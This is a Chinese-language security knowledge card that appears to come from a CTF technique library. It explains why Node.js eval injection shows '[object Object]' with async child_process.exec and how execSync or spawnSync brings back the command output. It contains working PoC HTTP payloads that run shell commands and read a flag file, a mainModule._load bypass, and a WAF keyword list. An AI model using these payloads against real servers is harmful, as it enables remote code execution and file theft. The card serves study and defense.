---
id: web-nodejs-eval-consolelog-wrapper-sync-child-process-output
title: eval 注入回显：异步 child_process 返回对象导致页面只显示 [object Object]，改用 execSync 或 spawnSync(...).stdout.toString() 同步取输出
type: scenario
domain: web
path: web/nodejs
technique: nodejs-eval-consolelog-sync-child-process-stdout
aliases:
- Node eval 无回显
- console.log 包裹 eval
- execSync 回显
- spawnSync stdout toString
- child_process 同步异步差异
tags:
- nodejs
- eval
- ssji
- child-process
- execsync
- spawnsync
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V849
  verified_at: '2026-11-16T06:47:07+08:00'
  notes: 已对照 10257 原文与 13 图核对：img 09 中 ?eval=require('child_process').exec('ls'); 页面回显 where is flag? [object Object]，img 10 execSync('cat fl00g.txt') 回显 flag，img 09(execSync ls) 回显目录列表，异步/同步 API 差异与卡片一致；封面 img 08 默认页亦显示 [object Object]。已修正原文作者对服务端代码的猜测：console.log(ChildProcess) 实际打印 util.inspect 对象结构而非 [object Object]（Node 20 实测），页面现象更符合 res.end('where is flag? ' + eval(...)) 字符串拼接；标题与原理/触发条件已改为不把 console.log 包裹当既定事实，保留作者推测为备注，核心技术结论（异步返回 ChildProcess 对象无回显、同步 execSync/spawnSync.stdout.toString 回显）不变。dedup 与 web-nodejs-ssji-eval-function-command-execution（通用 SSJI 综述）为 related 而非同卡，本卡聚焦异步/同步回显选择；report 中 duplicate 为自身已入库的自匹配；dup-scan.json 无涉及本篇 pair；原文无组件版本，affected_versions 留空正确。
---

## 一句话结论

当 Node.js 题目的注入点用 `eval()` 求值用户表达式并把结果直接拼进响应（原文页面回显 `where is flag? [object Object]`，作者推测外层是 `eval('console.log(' + 输入 + ')')`，但更可能是 `res.end('where is flag? ' + eval(...))` 这类字符串拼接）时，用异步的 `child_process.exec()` 只会返回一个 ChildProcess 对象，转为字符串即 `[object Object]` 而不是命令输出；改用同步的 `execSync()`，或 `spawnSync(...,[...]).stdout.toString()`，函数返回值就是命令 stdout，可直接进入响应回显。

## 原理

- 回显原理：若服务端把 eval 的返回值拼进响应（如 `res.end('where is flag? ' + eval(req.query.eval))`），响应里展示的就是该表达式的返回值；原文作者根据现象推测外层为 `eval('console.log(' + 输入 + ')')`，但 `console.log(ChildProcess)` 实际打印的是 util.inspect 的对象结构而非 `[object Object]`，页面出现的 `[object Object]` 更符合“对象被字符串拼接”的形态，两种包裹方式对本卡结论无影响。
- `child_process.exec(command, callback)` 是异步 API：它立即返回一个 `ChildProcess` 对象，命令输出只能通过回调的 `stdout` 参数拿到。回调在事件循环后续阶段才执行，表达式求值时返回的仍是对象，拼进响应后就是 `[object Object]`（ChildProcess 实例的字符串化结果），看不到命令结果。
- `child_process.execSync(command)` 是同步 API：阻塞事件循环直到子进程退出，直接返回命令的 stdout（Buffer/字符串），表达式值即为输出内容，console.log 打印出来就是命令回显。
- `child_process.spawnSync(command, args)` 返回结果对象，取 `.stdout.toString()` 得到 stdout；对带参数的命令（如 `spawnSync('cat', ['fl001g.txt'])`）比拼接 shell 字符串更可靠。
- 因此同一注入点下，“能否回显”取决于选同步还是异步 API，而不是命令是否执行；异步调用其实已经执行了命令，只是输出没有进入页面。
- 若目标代码没有 require（如 `Function` 构造器上下文），可用 `global.process.mainModule.constructor._load('child_process')` 取到模块后再调用同步方法。

## 触发条件

- 服务端把用户输入拼进 `eval`，且 eval 的结果被直接输出到响应（字符串拼接/模板渲染，或原文作者推测的 `console.log` 包裹）。
- 攻击者表达式可访问 `require`（CommonJS 模块作用域内的 eval）或 `global.process`（Function 构造器/全局作用域）。
- 目标进程可创建子进程（默认具备 child_process 能力）。

## 利用步骤

1. 用无副作用表达式确认回显形态：提交 `1+1`，若页面出现 `2`，说明输出的是 eval 表达式的值。
2. 先用异步 API 探测：`require('child_process').exec('ls');`，页面回显 `[object Object]` 说明命令已执行但输出异步丢失，同时确认 eval 与 require 可用。
3. 改用同步 API 回显：`require('child_process').execSync('ls')` 或 `require('child_process').spawnSync('ls').stdout.toString()`。
4. 读取目标文件：`require('child_process').execSync('cat fl00g.txt')`；带空格/参数复杂时用 spawnSync 数组参数。
5. 无 require 时换 `global.process.mainModule.constructor._load('child_process').execSync(...)`；命令过滤可换 spawn/spawnSync 或拆字符串（属于另一变体）。

## PoC

```http
GET /?eval=require('child_process').exec('ls'); HTTP/1.1
Host: target
```

页面回显：

```text
where is flag? [object Object]
```

改用同步 API：

```http
GET /?eval=require('child_process').execSync('ls') HTTP/1.1
Host: target
```

页面回显目录列表；继续：

```http
GET /?eval=require('child_process').execSync('cat fl00g.txt') HTTP/1.1
```

等价写法：

```javascript
require('child_process').spawnSync('cat', ['fl001g.txt']).stdout.toString()
global.process.mainModule.constructor._load('child_process').exec('calc')
```

## 变体与关联

- 变体：`spawn` 同样是异步返回 ChildProcess，需监听 stdout；`execFile` 异步、`execFileSync` 同步，规律一致。
- 变体：若代码用 `res.end(表达式)` 输出，异步 API 会触发 `res.end(ChildProcess)` 的类型错误或 `[object Object]`，同样换同步 API 即可。
- 变体：命令被关键字过滤时，可换 spawn/spawnSync 数组参数或拆分字符串，参见 [[web-nodejs-child-process-exec-keyword-waf-spawn-bypass]]。
- 关联：[[web-nodejs-ssji-eval-function-command-execution]]（Node eval/Function 注入到 child_process 的通用综述）；[[web-nodejs-eval-jsfuck-char-whitelist-rce]]（字符白名单下的等价构造）。
- 边界：eval 不在 CommonJS 作用域且 `process.mainModule` 不可用（新版本 ESM）时，需要改用 `process.binding`/`import()` 等取模块路径；命令本身被系统权限或沙箱限制时，回显技巧无关。

## 检测与防御

- 防御：禁止把用户输入交给 eval/Function；动态求值改用 JSON.parse 或 AST 白名单解释器；Node 进程降权并限制子进程创建。
- 检测：代码审计搜索 `eval('console.log('`、`eval(` + 用户输入；运行时监控 child_process 调用（exec/execSync/spawn/spawnSync）与异常子进程。
- 加固：WAF 对 `child_process`、`execSync`、`spawnSync`、`mainModule` 等关键字告警（仅辅助，可被拆分/编码绕过）；生产环境关闭调试输出。
